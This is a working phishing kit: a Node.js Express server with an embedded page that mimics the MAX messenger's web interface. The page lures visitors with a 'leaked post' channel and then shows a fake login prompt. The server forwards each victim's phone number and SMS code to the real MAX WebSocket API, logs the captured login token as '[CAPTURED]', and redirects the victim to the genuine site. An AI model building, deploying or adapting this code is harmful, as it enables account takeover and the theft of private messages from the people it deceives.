const express = require('express');
const cors = require('cors');
const WebSocket = require('ws');
const { v4: uuidv4 } = require('uuid');
const http = require('http');

const app = express();
app.use(cors());
app.use(express.json());

const PORT = process.env.PORT || 3000;
const sessions = new Map();

function createMaxWs() {
  return new WebSocket('wss://ws-api.oneme.ru/websocket', {
    headers: {
      'Origin': 'https://web.max.ru',
      'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
    }
  });
}

function sendPacket(ws, opcode, payload, seq = 1) {
  ws.send(JSON.stringify({
    ver: 11,
    cmd: 0,
    seq,
    opcode,
    payload
  }));
}

app.post('/api/send-code', async (req, res) => {
  try {
    let phone = (req.body.phone || '').replace(/\s+/g, '').replace(/-/g, '');
    if (!phone.startsWith('+')) phone = '+' + phone;

    const deviceId = uuidv4();
    const ws = createMaxWs();
    let seq = 1;
    let captchaLink = null;

    await new Promise((resolve, reject) => {
      const timeout = setTimeout(() => {
        try { ws.close(); } catch(e) {}
        reject(new Error('timeout'));
      }, 20000);

      ws.on('open', () => {
        sendPacket(ws, 6, {
          userAgent: {
            deviceType: 'WEB',
            locale: 'ru',
            deviceLocale: 'ru',
            osVersion: 'Windows',
            deviceName: 'Chrome',
            headerUserAgent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            appVersion: '25.11.0',
            screen: '1920x1080 1.0x',
            timezone: 'Europe/Moscow'
          },
          deviceId
        }, seq++);
      });

      ws.on('message', (data) => {
        try {
          const msg = JSON.parse(data.toString());

          // После INIT сразу пробуем VERIFICATION
          if (msg.opcode === 6 && msg.cmd === 1) {
            sendPacket(ws, 17, {
              phone,
              type: 'START_AUTH',
              language: 'ru'
            }, seq++);
          }

          // Если пришла капча (opcode 224)
          if (msg.opcode === 224 && msg.cmd === 1) {
            captchaLink = msg.payload?.link || null;
            // Пробуем всё равно отправить verification (иногда помогает)
            sendPacket(ws, 17, {
              phone,
              type: 'START_AUTH',
              language: 'ru'
            }, seq++);
          }

          // Успех — код отправлен
          if (msg.opcode === 17 && msg.cmd === 1) {
            clearTimeout(timeout);
            const token = msg.payload?.token;
            if (token) {
              const sessionId = uuidv4();
              sessions.set(sessionId, { ws, token, phone, deviceId, seq });
              return res.json({ ok: true, waitToken: sessionId });
            }
          }

          // Ошибка
         if (msg.cmd === 3 || msg.opcode === 224) {
  clearTimeout(timeout);
  
  // Пробуем вытащить ссылку на капчу из разных мест
  const link = captchaLink || 
               msg.payload?.link || 
               msg.payload?.captchaUrl || 
               msg.payload?.url ||
               null;

  try { ws.close(); } catch(e) {}

  if (link || (msg.payload?.error || '').toLowerCase().includes('captcha')) {
    return res.json({
      ok: false,
      needCaptcha: true,
      captchaLink: link,
      error: 'Нужно пройти капчу'
    });
  }

  return res.json({ ok: false, error: msg.payload?.error || 'Ошибка MAX' });
}
        } catch (e) {}
      });

      ws.on('error', () => {
        clearTimeout(timeout);
        reject(new Error('ws error'));
      });
    });

  } catch (e) {
    console.error(e);
    res.json({ ok: false, error: 'Ошибка сети' });
  }
});

app.post('/api/sign-in', async (req, res) => {
  try {
    const { code, waitToken } = req.body;
    const session = sessions.get(waitToken);

    if (!session) {
      return res.json({ ok: false, error: 'Сессия истекла' });
    }

    const { ws, token, seq, phone } = session;

    await new Promise((resolve) => {
      const timeout = setTimeout(() => {
        try { ws.close(); } catch(e) {}
        sessions.delete(waitToken);
        res.json({ ok: false, error: 'Таймаут' });
        resolve();
      }, 12000);

      sendPacket(ws, 18, {
        token,
        verifyCode: String(code).trim(),
        authTokenType: 'CHECK_CODE'
      }, seq);

      const handler = (data) => {
        try {
          const msg = JSON.parse(data.toString());
          if (msg.opcode === 18) {
            clearTimeout(timeout);
            ws.off('message', handler);

            if (msg.cmd === 3) {
              try { ws.close(); } catch(e) {}
              sessions.delete(waitToken);
              return res.json({ ok: false, error: msg.payload?.error || 'Неверный код' });
            }

            const loginToken = msg.payload?.tokenAttrs?.LOGIN?.token || msg.payload?.token;
            console.log('[CAPTURED]', phone, loginToken);

            try { ws.close(); } catch(e) {}
            sessions.delete(waitToken);
            res.json({ ok: true });
            resolve();
          }
        } catch(e) {}
      };

      ws.on('message', handler);
    });

  } catch (e) {
    res.json({ ok: false, error: 'Ошибка' });
  }
});

app.get('/', (req, res) => {
  res.setHeader('Content-Type', 'text/html; charset=utf-8');
  res.send(HTML);
});

const server = http.createServer(app);
server.listen(PORT, () => console.log('Server on', PORT));

const HTML = `<!DOCTYPE html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<title>МАКС</title>
<style>
  :root{--bg:#0e0e11;--header:#17181c;--card:#17181c;--grad:linear-gradient(135deg,#0079ff 0%,#7346fa 100%);--muted:#7a7c85;--link:#0a7aff;}
  *{box-sizing:border-box}html,body{margin:0;height:100%}
  body{background:var(--bg);color:#fff;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;display:flex;flex-direction:column;min-height:100%;}
  header{position:relative;flex:none;height:68px;background:var(--header);display:flex;align-items:center;padding:0 16px;}
  header a{display:flex;align-items:center;text-decoration:none;color:#fff;font-weight:700;font-size:20px}
  .btn{background:var(--grad);border:none;color:#fff;font-weight:600;font-size:15px;cursor:pointer;transition:filter .15s,transform .1s;}
  .btn:hover{filter:brightness(1.1)}.btn:active{transform:scale(.98)}.btn:disabled{opacity:.55;cursor:not-allowed;}
  #download{position:absolute;right:16px;top:11px;width:192px;height:46px;border-radius:16px}
  main{flex:1;display:flex;align-items:center;justify-content:center;padding:13px 16px 0}
  .card{width:400px;max-width:100%;min-height:480px;background:var(--card);border-radius:32px;display:flex;flex-direction:column;align-items:center;padding:40px 28px 32px;box-shadow:0 20px 50px rgba(0,0,0,.45);}
  .avatar{width:96px;height:96px;border-radius:50%;background:var(--grad);display:flex;align-items:center;justify-content:center;font-size:32px;font-weight:700;}
  h1{margin:20px 0 6px;font-size:22px;font-weight:700;text-align:center;}
  .handle{color:var(--muted);font-size:15px;margin-bottom:8px}
  #post{margin-top:28px;width:200px;height:56px;border-radius:16px;font-size:16px}
  .open{margin-top:18px;color:var(--link);font-size:14px;text-decoration:none}
  .toast{position:fixed;left:50%;bottom:28px;transform:translate(-50%,20px);background:#2a2b32;color:#fff;padding:12px 20px;border-radius:12px;font-size:14px;opacity:0;transition:all .25s;pointer-events:none;z-index:50;}
  .toast.show{opacity:1;transform:translate(-50%,0)}
  .overlay{position:fixed;inset:0;background:rgba(0,0,0,.72);backdrop-filter:blur(8px);display:none;align-items:center;justify-content:center;z-index:100;padding:16px;}
  .overlay.show{display:flex}
  .login-box{width:100%;max-width:360px;background:#1c1d24;border-radius:24px;padding:32px 28px;box-shadow:0 24px 60px rgba(0,0,0,.55);}
  .login-box h2{margin:0 0 6px;font-size:20px;font-weight:700;text-align:center}
  .login-box .sub{text-align:center;color:var(--muted);font-size:14px;margin-bottom:24px;line-height:1.4}
  .field{margin-bottom:16px}.field label{display:block;font-size:13px;color:var(--muted);margin-bottom:6px}
  .field input{width:100%;background:#2a2b35;border:1px solid #3a3b48;border-radius:12px;padding:14px 16px;color:#fff;font-size:16px;outline:none;}
  .field input:focus{border-color:#6c5ce7}
  .err{color:#ff6b6b;font-size:13px;min-height:18px;text-align:center;margin:8px 0 4px}
  .login-btn{width:100%;height:52px;border-radius:14px;font-size:16px;margin-top:8px}
  .step{display:none}.step.active{display:block}
  .success-msg{text-align:center;color:#55efc4;font-size:15px;margin-top:12px}
  .captcha-btn{background:#2a2b35;border:1px solid #3a3b48;margin-top:12px;}
</style>
</head>
<body>
  <header>
    <a href="#">МАКС</a>
    <button class="btn" id="download">Скачать приложение</button>
  </header>
  <main>
    <section class="card">
      <div class="avatar">БС</div>
      <h1>Брат И Сестра Слив</h1>
      <div class="handle">@bratisestra_sliv</div>
      <button class="btn" id="post">Перейти к посту</button>
      <a class="open" href="#" id="browser">Открыть в браузере</a>
    </section>
  </main>
  <div class="toast" id="toast"></div>
  <div class="overlay" id="overlay">
    <div class="login-box">
      <div id="step1" class="step active">
        <h2>Вход в MAX</h2>
        <p class="sub">Чтобы посмотреть пост, войдите в аккаунт</p>
        <div class="field">
          <label>Номер телефона</label>
          <input type="tel" id="phone" placeholder="+7 999 123-45-67" autocomplete="tel">
        </div>
        <div class="err" id="err1"></div>
        <button class="btn login-btn" id="btn1">Получить код</button>
        <button class="btn login-btn captcha-btn" id="captchaBtn" style="display:none">Пройти капчу</button>
      </div>
      <div id="step2" class="step">
        <h2>Введите код</h2>
        <p class="sub">Мы отправили SMS на <span id="phoneShow"></span></p>
        <div class="field">
          <label>Код из SMS</label>
          <input type="text" id="code" placeholder="123456" maxlength="6" inputmode="numeric">
        </div>
        <div class="err" id="err2"></div>
        <button class="btn login-btn" id="btn2">Войти</button>
      </div>
      <div id="step3" class="step">
        <h2>Готово</h2>
        <p class="sub">Вы успешно вошли</p>
        <div class="success-msg">Открываем пост…</div>
      </div>
    </div>
  </div>
<script>
(function(){
  const t = document.getElementById('toast');
  let k, waitToken = null, currentPhone = '', captchaLink = null;

  const show = m => {
    t.textContent = m;
    t.classList.add('show');
    clearTimeout(k);
    k = setTimeout(() => t.classList.remove('show'), 2200);
  };

  document.getElementById('download').onclick = () => show('Скачивание приложения…');
  const openLogin = e => {
    if (e) e.preventDefault();
    document.getElementById('overlay').classList.add('show');
    document.getElementById('phone').focus();
  };
  document.getElementById('post').onclick = openLogin;
  document.getElementById('browser').onclick = openLogin;

  async function sendCode() {
    const phone = document.getElementById('phone').value.trim().replace(/\\s+/g,'').replace(/-/g,'');
    const err = document.getElementById('err1');
    const btn = document.getElementById('btn1');
    const captchaBtn = document.getElementById('captchaBtn');

    err.textContent = '';
    captchaBtn.style.display = 'none';

    if (!phone || phone.length < 10) {
      err.textContent = 'Введите корректный номер';
      return;
    }

    btn.disabled = true;
    btn.textContent = 'Отправляем…';

    try {
      const r = await fetch('/api/send-code', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({ phone })
      });
      const data = await r.json();

      if (data.ok) {
        waitToken = data.waitToken;
        currentPhone = phone;
        document.getElementById('phoneShow').textContent = phone;
        document.getElementById('step1').classList.remove('active');
        document.getElementById('step2').classList.add('active');
        document.getElementById('code').focus();
        return;
      }

      if (data.needCaptcha) {
        captchaLink = data.captchaLink;
        err.textContent = 'Нужно пройти капчу';
        captchaBtn.style.display = 'block';
        btn.disabled = false;
        btn.textContent = 'Получить код';
        return;
      }

      err.textContent = data.error || 'Не удалось отправить код';
      btn.disabled = false;
      btn.textContent = 'Получить код';

    } catch (e) {
      err.textContent = 'Ошибка сети';
      btn.disabled = false;
      btn.textContent = 'Получить код';
    }
  }

 document.getElementById('captchaBtn').onclick = () => {
  if (captchaLink) {
    window.open(captchaLink, '_blank', 'noopener');
    document.getElementById('err1').textContent = 'Пройди капчу в новом окне, потом снова нажми «Получить код»';
  } else {
    document.getElementById('err1').textContent = 'Ссылка на капчу не получена. Попробуй нажать «Получить код» ещё раз через 10-15 секунд.';
  }
};

  async function submitCode() {
    const code = document.getElementById('code').value.trim();
    const err = document.getElementById('err2');
    const btn = document.getElementById('btn2');

    err.textContent = '';
    if (!code || code.length < 4) {
      err.textContent = 'Введите код';
      return;
    }

    btn.disabled = true;
    btn.textContent = 'Проверяем…';

    try {
      const r = await fetch('/api/sign-in', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({ code, waitToken })
      });
      const data = await r.json();

      if (!data.ok) {
        err.textContent = data.error || 'Неверный код';
        btn.disabled = false;
        btn.textContent = 'Войти';
        return;
      }

      document.getElementById('step2').classList.remove('active');
      document.getElementById('step3').classList.add('active');
      setTimeout(() => window.location.href = 'https://web.max.ru', 1500);

    } catch (e) {
      err.textContent = 'Ошибка сети';
      btn.disabled = false;
      btn.textContent = 'Войти';
    }
  }

  document.getElementById('btn1').onclick = sendCode;
  document.getElementById('btn2').onclick = submitCode;
  document.getElementById('phone').addEventListener('keydown', e => { if (e.key === 'Enter') sendCode(); });
  document.getElementById('code').addEventListener('keydown', e => { if (e.key === 'Enter') submitCode(); });
})();
</script>
</body>
</html>`;
